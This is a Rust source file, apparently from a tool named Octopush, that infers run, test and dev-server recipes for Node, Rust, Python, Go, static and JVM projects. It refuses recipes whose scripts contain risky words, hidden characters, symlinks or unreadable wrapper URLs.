        if opened > MAX_SCAN_DIRS {
            return (found, true);
        }
        // A package.json that is a link or can't be read is listed too (as
        // `null`), so its folder is checked ([`odd_files`]) and not skipped.
        let pkg = package_in(&dir).or_else(|| std::fs::symlink_metadata(dir.join("package.json")).is_ok().then_some(Value::Null));
        if let Some(pkg) = pkg {
            if found.len() >= MAX_PACKAGES {
                return (found, true);
            }
            found.push((if rel.is_empty() { "package.json".to_string() } else { format!("{rel}/package.json") }, pkg));
        }
        if depth >= MAX_SCAN_DEPTH {
            continue;
        }
        let Ok(entries) = std::fs::read_dir(&dir) else { continue };
        let mut names: Vec<String> = entries
            .filter_map(Result::ok)
            .filter(|e| e.file_type().is_ok_and(|t| t.is_dir()))
            .filter_map(|e| e.file_name().to_str().map(str::to_string))
            .filter(|n| !n.starts_with('.') && !SKIP_DIRS.contains(&n.as_str()))
            .collect();
        names.sort();
        for name in names {
            let rel = if rel.is_empty() { name.clone() } else { format!("{rel}/{name}") };
            queue.push_back((dir.join(&name), rel, depth + 1));
        }
    }
    (found, false)
}

/// The package.json in `dir`, when it is a plain file that parses.
fn package_in(dir: &Path) -> Option<Value> {
    read_small(&dir.join("package.json")).and_then(|t| serde_json::from_str::<Value>(&t).ok()).filter(Value::is_object)
}

/// The Python setup inference writes when a project has no `.venv` yet.
const VENV_SETUP: &str = "python3 -m venv .venv && .venv/bin/python -m pip install -e .";

/// The one scope check, run for every recipe whatever its command, before
/// it is shown ([`with_scripts`]), offered on its own ([`infer`]), taken as
/// saved ([`report`]), kept ([`confirmation_for`]) or run
/// (`exec::preflight`): what its lines start ([`reached`]: every part of
/// its setup and command, and of every package script they reach, is one
/// of the forms [`parse_command`] follows, or the recipe isn't resolved),
/// each project file an interpreter is given and, for a toolchain's fixed
/// line, its settings (a link or a folder there can't be hashed), project package-manager settings from the root down
/// ([`pm_config`]), and links, odd files and hidden characters in scope
/// ([`odd_files`]); [`execution_lines`] binds a choice to all of it. Reads,
/// runs nothing.
pub fn recipe_run(root: &Path, recipe: &Recipe) -> ScriptRun {
    let dir = folder(root, recipe);
    let pkg = package_in(&dir);
    let (mut run, why) = reached(pkg.as_ref(), recipe);
    // A line that isn't followed is shown and confirmed every time, never
    // kept as chosen or offered on its own.
    if let Some(why) = why {
        run.unfollowed.insert(0, (String::new(), why));
    }
    // The scope checks don't depend on the command: project package-manager
    // settings anywhere from the root down can point a call anywhere, and a
    // link, an odd file or a hidden character there is read by a package
    // manager while Octopush can't show or hash it.
    run.pm_config = pm_config(root, recipe);
    if let Some(pkg) = pkg.as_ref().filter(|_| run.pm_config.is_some()) {
        add_every_script(pkg, &Scope::of(Some(pkg)), &mut run, &mut Vec::new());
    }
    let config = config_dirs(root, recipe);
    run.links = odd_files(&config);
    // A file an interpreter is given is hashed as a plain file: a link or a
    // folder of that name would run what the hash doesn't cover.
    for file in &run.files {
        if let Some(odd) = not_plain(&dir.join(file), true) {
            run.links.push(format!("{file} {odd}"));
        }
    }
    // Nor may a file or a folder a line names be reached through a link:
    // the toolchain would follow it out of what is hashed and shown.
    for (path, whole) in run.files.iter().map(|f| (f, false)).chain(run.dirs.iter().map(|d| (d, true))) {
        if let Some(link) = linked_on_the_way(&dir, path, whole) {
            run.links.push(format!("{path} is reached through a link ({link})"));
        }
    }
    // A wrapper downloads what its properties name: Octopush must be able
    // to say which distribution that is ([`wrapper_url`]).
    for (script, properties) in WRAPPERS {
        if run.files.iter().any(|f| f == script) {
            if let Err(why) = wrapper_url(&dir.join(properties)) {
                run.links.push(format!("{properties} {why}"));
            }
        }
    }
    // A toolchain's settings are hashed as plain files too ([`toolchain_lines`]),
    // and all of them: past the cap, some would fall out of the fingerprint.
    if run.fixed {
        for (at_dir, at) in toolchain_dirs(root, recipe, &run) {
            let (names, cut) = toolchain_scan(&at_dir);
            if cut {
                let place = if at.is_empty() { "the workspace root".to_string() } else { at.trim_end_matches('/').to_string() };
                run.links.push(format!("{place} holds more project, requirements or compose files than Octopush hashes ({MAX_PATTERN_FILES})"));
            }
            for name in names {
                if let Some(odd) = not_plain(&at_dir.join(&name), true) {
                    run.links.push(format!("{at}{name} {odd}"));
                }
            }
        }
    }
    // `docker compose up` runs what the compose files say, outside any
    // sandbox of the app's: they are read and checked, and anything
    // Octopush can't read as Docker does stops the recipe.
    if run.compose {
        match compose::read(&dir) {
            Ok(plan) => {
                if let Some((name, word)) = plan.services.iter().find_map(|s| risky(&s.name).map(|word| (s.name.clone(), word))) {
                    run.links.push(format!("its compose service {name} has a name that holds \"{}\"", word.trim()));
                }
                for name in compose_secret_files(&plan) {
                    if let Some(odd) = not_plain(&dir.join(&name), true) {
                        run.links.push(format!("{name} {odd}"));
                    }
                }
            }
            Err(why) => run.links.push(why),
        }
    }
    run.hidden = hidden_in_scope(&config);
    let own = [Some(recipe.label.as_str()), recipe.command.as_deref(), recipe.setup.as_deref(), recipe.target.as_deref()];
    if own.into_iter().flatten().any(crate::workspace_setup::hides_characters) {
        run.links.insert(0, "its own label or line holds a character that can hide what runs".to_string());
    }
    // What couldn't be resolved could reach any package of the workspace
    // (`--prefix`, `cd`, a runner, `.npmrc`): every one's scripts are listed
    // and checked.
    if !run.resolved() {
        let own = if recipe.cwd == "." { "package.json".to_string() } else { format!("{}/package.json", recipe.cwd) };
        let (packages, cut) = workspace_packages(root);
        run.every = true;
        run.scan_cut = cut;
        run.packages = packages.iter().map(|(path, _)| path.clone()).collect();
        // And every package folder it shows: a link there hides what it runs too.
        let dirs = scope_dirs(root, recipe, &run);
        for odd in odd_files(&dirs[config.len()..]) {
            if !run.links.contains(&odd) {
                run.links.push(odd);
            }
        }
        for hidden in hidden_in_scope(&dirs[config.len()..]) {
            if !run.hidden.contains(&hidden) {
                run.hidden.push(hidden);
            }
        }
        for (path, pkg) in packages.iter().filter(|(path, _)| *path != own) {
            let Some(scripts) = pkg.get("scripts").and_then(Value::as_object) else { continue };
            for (name, body) in scripts {
                if let Some(body) = body.as_str() {
                    run.scripts.push((format!("{name} ({path})"), body.to_string()));
                }
            }
        }
    }
    run
}

/// Why what a recipe runs keeps it from running, or `None`: a script, or a
/// project file's path, holds a [`RISKY`] word, or the scripts nest too deep
/// to show. Pure.
pub fn risky_scripts(run: &ScriptRun) -> Option<String> {
    if let Some(odd) = run.links.first() {
        return Some(format!(
            "Not run: {odd}, so what would run isn't what Octopush shows and checks. Run it yourself in a terminal if you mean it."
        ));
    }
    if let Some((name, _)) = run.scripts.iter().find(|(_, body)| crate::workspace_setup::hides_characters(body)) {
        return Some(format!(
            "Not run: its \"{name}\" script holds a character that can hide what runs (a non-breaking space, a bidirectional mark or an invisible letter), so what it shows isn't what runs. Run it yourself in a terminal if you mean it."
        ));
    }
    if run.scan_cut {
        return Some(format!(
            "Not run: the workspace has more package.json files than Octopush reads ({MAX_PACKAGES}), so it can't check every script this could start. Run it yourself in a terminal if you mean it."
        ));
    }
    if run.too_deep {
        return Some(format!(
            "Not run: its package scripts call each other more than {MAX_SCRIPT_DEPTH} levels deep, so Octopush can't show all it runs. Run it yourself in a terminal if you mean it."
        ));
    }
    let script = run.scripts.iter().find_map(|(name, body)| {
        risky(body).map(|word| {
            format!(
                "Not run: its \"{name}\" script holds \"{}\" ({body}), and Octopush doesn't start a script that does more than serve, test or print a usage. Run it yourself in a terminal if you mean it.",
                word.trim()
            )
        })
    });
    script.or_else(|| {
        run.files.iter().find_map(|file| {
            risky(file).map(|word| {
                format!("Not run: it runs {file}, whose name holds \"{}\". Run it yourself in a terminal if you mean it.", word.trim())
            })
        })
    })
}

/// What a recipe's evidence and dialog say of a project file it runs.
pub fn runs_file(file: &str) -> String {
    format!("runs {file}")
}

/// Evidence lines for what a recipe's line runs besides its own script.
fn hook_evidence(recipe: &mut Recipe, run: &ScriptRun, own: &str) {
    for (name, body) in run.scripts.iter().filter(|(n, _)| n != own) {
        recipe.evidence.push(format!("it also runs the \"{name}\" script: {body}"));
    }
    if !run.files.is_empty() {
        recipe.evidence.push(format!(
            "it runs project code ({}), so what it does is up to that code",
            run.files.iter().map(|f| runs_file(f)).collect::<Vec<_>>().join(", ")
        ));
    }
    for name in &run.shell {
        recipe.evidence.push(format!("it runs project code: the \"{name}\" script is a shell line, shown whole"));
    }
    if !run.tools.is_empty() {
        recipe.evidence.push(format!("it runs project code: {} loads the project's own files and settings", run.tools.join(", ")));
    }
}

/// The package manager a Node project uses, by its lockfile.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum NodeRunner {
    Npm,
    Pnpm,
    Yarn,
    Bun,
}

impl NodeRunner {
    fn of(dir: &Path, pkg: &Value) -> Self {
        let declared = pkg.get("packageManager").and_then(Value::as_str).unwrap_or("");
        if is_file(&dir.join("pnpm-lock.yaml")) || declared.starts_with("pnpm@") {
            NodeRunner::Pnpm
        } else if is_file(&dir.join("yarn.lock")) || declared.starts_with("yarn@") {
            NodeRunner::Yarn
        } else if is_file(&dir.join("bun.lockb")) || is_file(&dir.join("bun.lock")) || declared.starts_with("bun@") {
            NodeRunner::Bun
        } else {
            NodeRunner::Npm
        }
    }

    fn name(self) -> &'static str {
        match self {
            NodeRunner::Npm => "npm",
            NodeRunner::Pnpm => "pnpm",
            NodeRunner::Yarn => "yarn",
            NodeRunner::Bun => "bun",
        }
    }

    /// Run `script`, passing `args` to it. Pure.
    fn run(self, script: &str, args: &str) -> String {
        match (self, args.is_empty()) {
            (_, true) => format!("{} run {script}", self.name()),
            (NodeRunner::Npm, false) => format!("npm run {script} -- {args}"),
            (_, false) => format!("{} run {script} {args}", self.name()),
        }
    }

    /// The project's test script. `bun test` is Bun's own runner, so Bun
    /// runs the script by name.
    fn test(self) -> String {
        match self {
            NodeRunner::Bun => "bun run test".to_string(),
            _ => format!("{} test", self.name()),
        }
    }
}

/// The names of a package's dependencies and dev dependencies.
fn node_deps(pkg: &Value) -> Vec<&str> {
    ["dependencies", "devDependencies"]
        .iter()
        .filter_map(|k| pkg.get(*k).and_then(Value::as_object))
        .flat_map(|m| m.keys().map(String::as_str))
        .collect()
}

fn node_script<'a>(pkg: &'a Value, name: &str) -> Option<&'a str> {
    pkg.get("scripts").and_then(|s| s.get(name)).and_then(Value::as_str).map(str::trim).filter(|s| !s.is_empty())
}

/// An install first, when the project has dependencies and none are installed.
fn node_setup(dir: &Path, pkg: &Value, pm: NodeRunner, mut recipe: Recipe) -> Recipe {
    if !node_deps(pkg).is_empty() && !dir.join("node_modules").exists() {
        recipe.setup = Some(format!("{} install", pm.name()));
        recipe.evidence.push(format!("node_modules is missing, so it installs the dependencies first ({} install)", pm.name()));
    }
    recipe
}

/// Whether a `package.json` builds or serves something: a dev, start,
/// build, serve or preview script, or a framework it depends on.
fn node_tooling(pkg: &Value) -> bool {
    ["dev", "start", "build", "serve", "preview"].iter().any(|s| node_script(pkg, s).is_some())
        || node_deps(pkg).iter().any(|d| FRAMEWORKS.iter().any(|f| f.package == *d))
}

/// A web app's dev server: the `dev` script, else `start`, when the
/// project names a framework or server and the script does nothing risky.
fn node_web(dir: &Path, rel: &str, pkg: &Value, pm: NodeRunner) -> Option<Recipe> {
    let (name, script) = ["dev", "start"].iter().find_map(|n| node_script(pkg, n).map(|s| (*n, s)))?;
    if risky(script).is_some() {
        return None;
    }
    let deps = node_deps(pkg);
    let program = script.split_whitespace().next().unwrap_or("");
    let framework = FRAMEWORKS
        .iter()
        .find(|f| deps.contains(&f.package))
        .or_else(|| FRAMEWORKS.iter().find(|f| f.programs.contains(&program)))?;
    // `--port` reaches the server only when the script is that one program.
    let single = !script.contains(['&', '|', ';', '`', '$', '>', '<']);
    let flag = framework.takes_port && single && framework.programs.contains(&program);
    let args = if flag { format!("--port {PORT_PLACEHOLDER}") } else { String::new() };
    let mut recipe = Recipe::new(RecipeKind::WebDev, framework.label, rel)
        .command(pm.run(name, &args))
        .because(format!("package.json {} has a \"{name}\" script: {script}", place(rel)))
        .because(format!("it depends on {}", framework.package));
    recipe.port = Some(WORKSPACE_PORT);
    recipe.evidence.push(if flag {
        "it gets the workspace's port with --port, and PORT is set too".to_string()
    } else {
        "it gets the workspace's port as PORT".to_string()
    });
    with_hooks(node_setup(dir, pkg, pm, recipe), pkg, name)
}

/// `recipe` with the lifecycle scripts its line runs in its evidence, or
/// `None` when one of them, or `own` itself, does something risky or isn't
/// followed. A recipe whose own line isn't followed is kept for [`infer`],
/// which withholds it and says why.
fn with_hooks(mut recipe: Recipe, pkg: &Value, own: &str) -> Option<Recipe> {
    let (found, why) = reached(Some(pkg), &recipe);
    // What can't be followed, or is risky, is never offered automatically.
    if risky_scripts(&found).is_some() || (why.is_none() && !found.unfollowed.is_empty()) {
        return None;
    }
    hook_evidence(&mut recipe, &found, own);
    recipe.runs_project_code = found.runs_project_code();
    Some(recipe)
}

/// A package's `bin`: the entry named after the package, else the first.
fn node_bin(dir: &Path, rel: &str, pkg: &Value, pm: NodeRunner) -> Option<Recipe> {
    let own = pkg.get("name").and_then(Value::as_str).unwrap_or("");
    let (bin, path) = match pkg.get("bin")? {
        Value::String(p) => (own.rsplit('/').next().unwrap_or(own).to_string(), p.clone()),
        Value::Object(m) => {
            let (k, v) = m.iter().find(|(k, _)| k.as_str() == own).or_else(|| m.iter().next())?;
            (k.clone(), v.as_str()?.to_string())
        }
        _ => return None,
    };
    let path = path.trim_start_matches("./").to_string();
    let js = [".js", ".mjs", ".cjs"].iter().any(|e| path.ends_with(e));
    if !js || !safe_relative(&path) || !is_file(&dir.join(&path)) || risky(&bin).is_some() || risky(&path).is_some() {
        return None;
    }
    let label = if bin.is_empty() { format!("Node CLI: {path}") } else { format!("Node CLI: {bin}") };
    let recipe = Recipe::new(RecipeKind::Cli, label, rel)
        .command(format!("node {path} --help"))
        .because(format!("package.json {} declares it as a bin: {path}", place(rel)))
        .because(HELP_EVIDENCE);
    with_hooks(node_setup(dir, pkg, pm, recipe), pkg, "")
}

/// What a CLI recipe's evidence says of `--help`. Never "safe": a program
/// decides what its `--help` does.
const HELP_EVIDENCE: &str = "it runs once with --help, to show its usage";

/// The `test` script, unless it is npm's placeholder or does something risky.
fn node_tests(rel: &str, pkg: &Value, pm: NodeRunner) -> Option<Recipe> {
    let script = node_script(pkg, "test")?;
    if script.contains("no test specified") || risky(script).is_some() {
        return None;
    }
    let recipe = Recipe::new(RecipeKind::Tests, "JavaScript tests", rel)
        .command(pm.test())
        .because(format!("package.json {} has a \"test\" script: {script}", place(rel)));
    with_hooks(recipe, pkg, "test")
}

// ─── Static ─────────────────────────────────────────────────────────

/// An HTML page with no build tooling: `index.html` in the folder, else in
/// `public`, `site`, `docs` or `www` when the folder is no project of
/// another kind, else the folder's one `.html` file.
fn static_site(dir: &Path, rel: &str, pkg: Option<&Value>) -> Option<Recipe> {
    if pkg.is_some_and(node_tooling) {
        return None;
    }
    let make = |sub: &str, entry: &str, why: String| {
        let cwd = join_rel(rel, sub);
        let mut recipe = Recipe::new(RecipeKind::Static, format!("Static page: {}", join_rel(&cwd, entry)), &cwd).because(why);
        recipe.target = Some(entry.to_string());
        recipe.port = Some(WORKSPACE_PORT);
        recipe.evidence.push(if pkg.is_some() {
            "package.json has no dev, start or build script, so there is nothing to build".to_string()
        } else {
            "no package.json, so there is nothing to build".to_string()
        });
        recipe.evidence.push("Octopush serves it read-only on 127.0.0.1, on the workspace's port".to_string());
        recipe
    };
    if is_file(&dir.join("index.html")) {
        return Some(make("", "index.html", format!("index.html {}", place(rel))));
    }
    let other_project = ["Cargo.toml", "pyproject.toml", "setup.py", "go.mod"].iter().any(|f| is_file(&dir.join(f)));
    if !other_project {
        for sub in ["public", "site", "docs", "www"] {
            if is_dir(&dir.join(sub)) && is_file(&dir.join(sub).join("index.html")) {
                return Some(make(sub, "index.html", format!("index.html in {}", join_rel(rel, sub))));
            }
        }
    }
    let pages: Vec<String> = std::fs::read_dir(dir)
        .ok()?
        .filter_map(Result::ok)
        .filter(|e| e.file_type().is_ok_and(|t| t.is_file()))
        .filter_map(|e| e.file_name().to_str().map(str::to_string))
        .filter(|n| safe_name(n) && (n.ends_with(".html") || n.ends_with(".htm")))
        .take(2)
        .collect();
    match pages.as_slice() {
        [page] => Some(make("", page, format!("{page} {}, the folder's only page", place(rel)))),
        _ => None,
    }
}

// ─── Rust ───────────────────────────────────────────────────────────

/// A package's binaries (`[[bin]]`, `src/main.rs`, `src/bin/*.rs`), run with
/// `--help`, and its tests.
fn cargo_recipes(dir: &Path, rel: &str, cargo: &toml::Table) -> Vec<Recipe> {
    let mut out = Vec::new();
    let package = cargo.get("package").and_then(toml::Value::as_table);
    let name = package.and_then(|p| p.get("name")).and_then(toml::Value::as_str).unwrap_or("");
    let mut bins: Vec<String> = cargo
        .get("bin")
        .and_then(toml::Value::as_array)
        .map(|a| a.iter().filter_map(|b| b.get("name").and_then(toml::Value::as_str).map(str::to_string)).collect())
        .unwrap_or_default();
    if package.is_some() && is_file(&dir.join("src/main.rs")) && !name.is_empty() && !bins.iter().any(|b| b == name) {
        bins.push(name.to_string());
    }
    if package.is_some() && bins.is_empty() {
        if let Ok(entries) = std::fs::read_dir(dir.join("src/bin")) {
            let mut found: Vec<String> = entries
                .filter_map(Result::ok)
                .filter_map(|e| e.file_name().to_str().and_then(|n| n.strip_suffix(".rs")).map(str::to_string))
                .collect();
            found.sort();
            bins.extend(found);
        }
    }
    bins.retain(|b| safe_name(b) && risky(b).is_none());
    if let Some(bin) = bins.iter().find(|b| b.as_str() == name).or_else(|| bins.first()) {
        let command = if bins.len() == 1 {
            "cargo run --quiet -- --help".to_string()
        } else {
            format!("cargo run --quiet --bin {bin} -- --help")
        };
        out.push(
            Recipe::new(RecipeKind::Cli, format!("Rust CLI: {bin}"), rel)
                .command(command)
                .because(format!("Cargo.toml {} builds a binary: {bin}", place(rel)))
                .because(HELP_EVIDENCE),
        );
    }
    if package.is_some() || cargo.contains_key("workspace") {
        out.push(
            Recipe::new(RecipeKind::Tests, "Rust tests", rel)
                .command("cargo test")
                .because(format!("Cargo.toml {}", place(rel))),
        );
    }
    out
}

// ─── Python ─────────────────────────────────────────────────────────

/// How a Python project runs its tools.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum PyRunner {
    Uv,
    Poetry,
    /// A `.venv` of the project's own, made on first run.
    Venv,
}

/// The name of the first `console_scripts` entry point in `text` (a
/// setup.py or setup.cfg). Pure.
fn console_script(text: &str) -> Option<String> {
    let at = text.find("console_scripts")?;
    let pattern = regex::Regex::new(r"([A-Za-z0-9_.-]+)\s*=\s*[A-Za-z0-9_.]+:[A-Za-z0-9_.]+").ok()?;
    pattern.captures(&text[at..]).map(|c| c[1].to_string())
}

/// A pyproject's `[project.scripts]` (or Poetry's) first entry.
fn pyproject_script(py: &toml::Table) -> Option<String> {
    let project = py.get("project").and_then(|p| p.get("scripts")).and_then(toml::Value::as_table);
    let poetry = py.get("tool").and_then(|t| t.get("poetry")).and_then(|p| p.get("scripts")).and_then(toml::Value::as_table);
    project.or(poetry).and_then(|t| t.keys().next().cloned())
}

/// A Python project's console script, run with `--help`, and its pytest tests.
fn python_recipes(dir: &Path, rel: &str, pyproject: Option<&toml::Table>) -> Vec<Recipe> {
    let mut out = Vec::new();
    let setup_py = read_small(&dir.join("setup.py"));
    let setup_cfg = read_small(&dir.join("setup.cfg"));
    if pyproject.is_none() && setup_py.is_none() && setup_cfg.is_none() && !is_file(&dir.join("pytest.ini")) {
        return out;
    }
    let runner = python_runner(dir, pyproject);
    let venv = is_dir(&dir.join(".venv"));
    let script = pyproject
        .and_then(pyproject_script)
        .or_else(|| setup_py.as_deref().and_then(console_script))
        .or_else(|| setup_cfg.as_deref().and_then(console_script))
        .filter(|s| safe_name(s) && risky(s).is_none());
    if let Some(name) = script {
        let source = if pyproject.is_some_and(|p| pyproject_script(p).is_some()) { "pyproject.toml" } else { "setup.py or setup.cfg" };
        let mut recipe = Recipe::new(RecipeKind::Cli, format!("Python CLI: {name}"), rel)
            .because(format!("{source} {} declares a console script: {name}", place(rel)))
            .because(HELP_EVIDENCE);
        match runner {
            PyRunner::Uv => {
                recipe.command = Some(format!("uv run {name} --help"));
                if !venv {
                    recipe.setup = Some("uv sync".to_string());
                    recipe.evidence.push("uv.lock, and no .venv yet, so it installs the project first (uv sync)".to_string());
                }
            }
            PyRunner::Poetry => {
                recipe.command = Some(format!("poetry run {name} --help"));
                recipe.setup = Some("poetry install".to_string());
                recipe.evidence.push("a Poetry project, so it installs the project first (poetry install)".to_string());
            }
            PyRunner::Venv => {
                recipe.command = Some(format!(".venv/bin/{name} --help"));
                if !is_file(&dir.join(".venv/bin").join(&name)) {
                    recipe.setup = Some(VENV_SETUP.to_string());
                    recipe.evidence.push("it installs the project into its own .venv first".to_string());
                }
            }
        }
        out.push(recipe);
    }
    let marked = is_file(&dir.join("pytest.ini"))
        || is_file(&dir.join("conftest.py"))
        || pyproject.is_some_and(|p| p.get("tool").and_then(|t| t.get("pytest")).is_some())
        || setup_cfg.as_deref().is_some_and(|t| t.contains("[tool:pytest]"))
        || has_python_tests(&dir.join("tests"));
    if marked {
        let command = match runner {
            PyRunner::Uv => "uv run pytest",
            PyRunner::Poetry => "poetry run pytest",
            PyRunner::Venv if venv => ".venv/bin/python -m pytest",
            PyRunner::Venv => "python3 -m pytest",
        };
        out.push(Recipe::new(RecipeKind::Tests, "Python tests (pytest)", rel).command(command).because(format!("pytest tests {}", place(rel))));
    }
    out
}

/// Whether `dir` holds a `test_*.py` or `*_test.py` file.
fn has_python_tests(dir: &Path) -> bool {
    std::fs::read_dir(dir).is_ok_and(|entries| {
        entries.filter_map(Result::ok).any(|e| {
            let name = e.file_name().to_string_lossy().into_owned();
            name.ends_with(".py") && (name.starts_with("test_") || name.ends_with("_test.py"))
        })
    })
}

// ─── Go ─────────────────────────────────────────────────────────────

/// A `main.go` (`package main`), run with `--help`, and the module's tests.
fn go_recipes(dir: &Path, rel: &str) -> Vec<Recipe> {
    let mut out = Vec::new();
    let module = is_file(&dir.join("go.mod"));
    let main = read_small(&dir.join("main.go")).is_some_and(|t| t.lines().any(|l| l.trim() == "package main"));
    if main {
        let command = if module { "go run . --help" } else { "go run main.go --help" };
        out.push(
            Recipe::new(RecipeKind::Cli, "Go program", rel)
                .command(command)
                .because(format!("main.go {} is package main, a compiled program", place(rel)))
                .because(HELP_EVIDENCE),
        );
    }
    if module && go_tests_in(dir, 2) {
        out.push(Recipe::new(RecipeKind::Tests, "Go tests", rel).command("go test ./...").because(format!("go.mod and _test.go files {}", place(rel))));
    }
    out
}

/// Whether `dir`, or a plain folder within `depth` levels, holds a `_test.go`.
fn go_tests_in(dir: &Path, depth: usize) -> bool {
    let Ok(entries) = std::fs::read_dir(dir) else { return false };
    entries.filter_map(Result::ok).take(500).any(|e| {
        let name = e.file_name().to_string_lossy().into_owned();
        match e.file_type() {
            Ok(t) if t.is_file() => name.ends_with("_test.go"),
            Ok(t) if t.is_dir() && depth > 0 && safe_name(&name) && !SKIP_DIRS.contains(&name.as_str()) => go_tests_in(&e.path(), depth - 1),
            _ => false,
        }
    })
}

// ─── Python web ─────────────────────────────────────────────────────

/// The packages a Python project declares, lowercase: each
/// `requirements*.txt` line's name, `[project].dependencies` and Poetry's
/// table. Reads, runs nothing.
fn python_deps(dir: &Path, pyproject: Option<&toml::Table>) -> Vec<String> {
    let name = |spec: &str| -> Option<String> {
        let name: String = spec.trim().chars().take_while(|c| c.is_ascii_alphanumeric() || "._-".contains(*c)).collect();
        (!name.is_empty()).then(|| name.to_ascii_lowercase().replace('_', "-"))
    };
    let mut deps = Vec::new();
    for file in toolchain_names(dir).iter().filter(|n| n.starts_with("requirements") && n.ends_with(".txt")) {
        let text = read_small(&dir.join(file)).unwrap_or_default();
        deps.extend(text.lines().filter(|l| !l.trim_start().starts_with(['#', '-'])).filter_map(name));
    }
    if let Some(py) = pyproject {
        let listed = py.get("project").and_then(|p| p.get("dependencies")).and_then(toml::Value::as_array);
        deps.extend(listed.into_iter().flatten().filter_map(toml::Value::as_str).filter_map(name));
        let poetry = py.get("tool").and_then(|t| t.get("poetry")).and_then(|p| p.get("dependencies")).and_then(toml::Value::as_table);
        deps.extend(poetry.into_iter().flat_map(|t| t.keys()).filter_map(|k| name(k)));
    }
    deps
}

/// How a Python project runs its tools: uv by its lockfile, Poetry by its
/// table or lockfile, else a `.venv` of its own.
fn python_runner(dir: &Path, pyproject: Option<&toml::Table>) -> PyRunner {
    let poetry = pyproject.is_some_and(|p| p.get("tool").and_then(|t| t.get("poetry")).is_some());
    if is_file(&dir.join("uv.lock")) {
        PyRunner::Uv
    } else if poetry || is_file(&dir.join("poetry.lock")) {
        PyRunner::Poetry
    } else {
        PyRunner::Venv
    }
}

/// The setup a `.venv` project installs from a requirements file.
const REQUIREMENTS_SETUP: &str = "python3 -m venv .venv && .venv/bin/python -m pip install -r requirements.txt";

/// The name `text` binds to a call of one of `classes` at the start of a
/// line (`app = FastAPI(`), when it is a plain identifier. Pure.
fn python_app(text: &str, classes: &[&str]) -> Option<String> {
    text.lines().find_map(|line| {
        let (name, call) = line.split_once('=')?;
        let name = name.trim_end();
        let plain = !name.is_empty() && !name.starts_with(|c: char| c.is_ascii_digit()) && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
        let call = call.trim_start();
        (plain && classes.iter().any(|class| call.strip_prefix(class).is_some_and(|rest| rest.starts_with('(')))).then(|| name.to_string())
    })
}

/// A Python web app's dev server, on loopback, on the workspace's port:
/// Django (`manage.py` and the package), else FastAPI or Starlette under
/// uvicorn, else Flask, each found from the declared packages and the
/// entry module that builds the app. It runs through the project's runner;
/// installing is its separate setup.
fn python_web(dir: &Path, rel: &str, pyproject: Option<&toml::Table>) -> Option<Recipe> {
    let deps = python_deps(dir, pyproject);
    let has = |name: &str| deps.iter().any(|d| d == name);
    let runner = python_runner(dir, pyproject);
    let lead = match runner {
        PyRunner::Uv => "uv run ",
        PyRunner::Poetry => "poetry run ",
        PyRunner::Venv => ".venv/bin/",
    };
    let entry = |files: &[&str], classes: &[&str]| -> Option<(String, String)> {
        files.iter().find_map(|file| {
            let name = python_app(&read_small(&dir.join(file))?, classes)?;
            // A name that says it does more than serve is never carried into a line.
            (risky(&name).is_none()).then(|| (file.trim_end_matches(".py").replace('/', "."), name))
        })
    };
    let (label, line, why) = if has("django") && is_file(&dir.join("manage.py")) {
        ("Django dev server".to_string(), format!("{lead}python manage.py runserver {PORT_PLACEHOLDER}"), format!("manage.py {}, and the project declares django", place(rel)))
    } else if let Some((module, app)) =
        (has("fastapi") || has("uvicorn") || has("starlette")).then(|| entry(&["main.py", "app.py", "app/main.py"], &["FastAPI", "Starlette"])).flatten()
    {
        let why = format!("{module} builds the app \"{app}\" {}, and the project declares fastapi or uvicorn", place(rel));
        ("FastAPI server (uvicorn)".to_string(), format!("{lead}uvicorn {module}:{app} --host 127.0.0.1 --port {PORT_PLACEHOLDER}"), why)
    } else if let Some((module, _)) = has("flask").then(|| entry(&["app.py", "wsgi.py", "main.py"], &["Flask"])).flatten() {
        let why = format!("{module}.py builds a Flask app {}, and the project declares flask", place(rel));
        ("Flask dev server".to_string(), format!("{lead}flask --app {module} run --host 127.0.0.1 --port {PORT_PLACEHOLDER}"), why)
    } else {
        return None;
    };
    let mut recipe = Recipe::new(RecipeKind::WebDev, label, rel).command(line).because(why);
    recipe.port = Some(WORKSPACE_PORT);
    recipe.evidence.push("it listens on 127.0.0.1, on the workspace's port".to_string());
    match runner {
        PyRunner::Uv => {
            if !is_dir(&dir.join(".venv")) {
                recipe.setup = Some("uv sync".to_string());
                recipe.evidence.push("uv.lock, and no .venv yet, so it installs the project first (uv sync)".to_string());
            }
        }
        PyRunner::Poetry => {
            recipe.setup = Some("poetry install".to_string());
            recipe.evidence.push("a Poetry project, so it installs the project first (poetry install)".to_string());
        }
        PyRunner::Venv if !is_file(&dir.join(".venv/bin/python")) => {
            let requirements = is_file(&dir.join("requirements.txt"));
            recipe.setup = Some(if requirements { REQUIREMENTS_SETUP } else { VENV_SETUP }.to_string());
            recipe.evidence.push(format!(
                "no .venv yet, so it makes one and installs {} first",
                if requirements { "what requirements.txt lists" } else { "the project" }
            ));
        }
        PyRunner::Venv => {}
    }
    Some(recipe)
}

// ─── The JVM ────────────────────────────────────────────────────────

/// The wrapper scripts a fixed line runs, each with the properties file
/// that names what it downloads.
const WRAPPERS: [(&str, &str); 2] = [("mvnw", ".mvn/wrapper/maven-wrapper.properties"), ("gradlew", "gradle/wrapper/gradle-wrapper.properties")];

/// The longest wrapper URL the evidence shows. A longer one stops the
/// recipe: it is never shown cut short.
const MAX_WRAPPER_URL: usize = 300;

/// The distribution a wrapper's properties file names, exactly as Java
/// reads it, or why Octopush can't say which one the wrapper would
/// download. Java reads a properties file as ISO-8859-1, ends a line at
/// `\n`, `\r\n` or a bare `\r`, joins continued lines, reads `\u` escapes
/// (in keys too) and takes the last of a repeated key; Octopush reads none
/// of that, so the file must be plain ASCII with no bare `\r`, no
/// character that can hide what it says and no backslash but the
/// customary `\:`, and must name `distributionUrl` exactly once. The value
/// is split from its key as Java splits it (whitespace, then at most one
/// `=` or `:`, then whitespace) and shown whole: printable ASCII, at most
/// [`MAX_WRAPPER_URL`] characters, never cut. Anything else stops the
/// recipe ([`recipe_run`]).
fn wrapper_url(properties: &Path) -> Result<String, String> {
    let Some(text) = read_small(properties) else {
        return Err("is missing, a link or too large, so Octopush can't tell what the wrapper downloads".to_string());
    };
    let bare_cr = text.match_indices('\r').any(|(at, _)| !text[at + 1..].starts_with('\n'));
    if !text.is_ascii() || bare_cr || crate::workspace_setup::hides_characters(&text) {
        return Err("holds a character Java reads differently (a lone carriage return, a non-ASCII or a hidden character), so Octopush can't tell which distribution the wrapper downloads".to_string());
    }
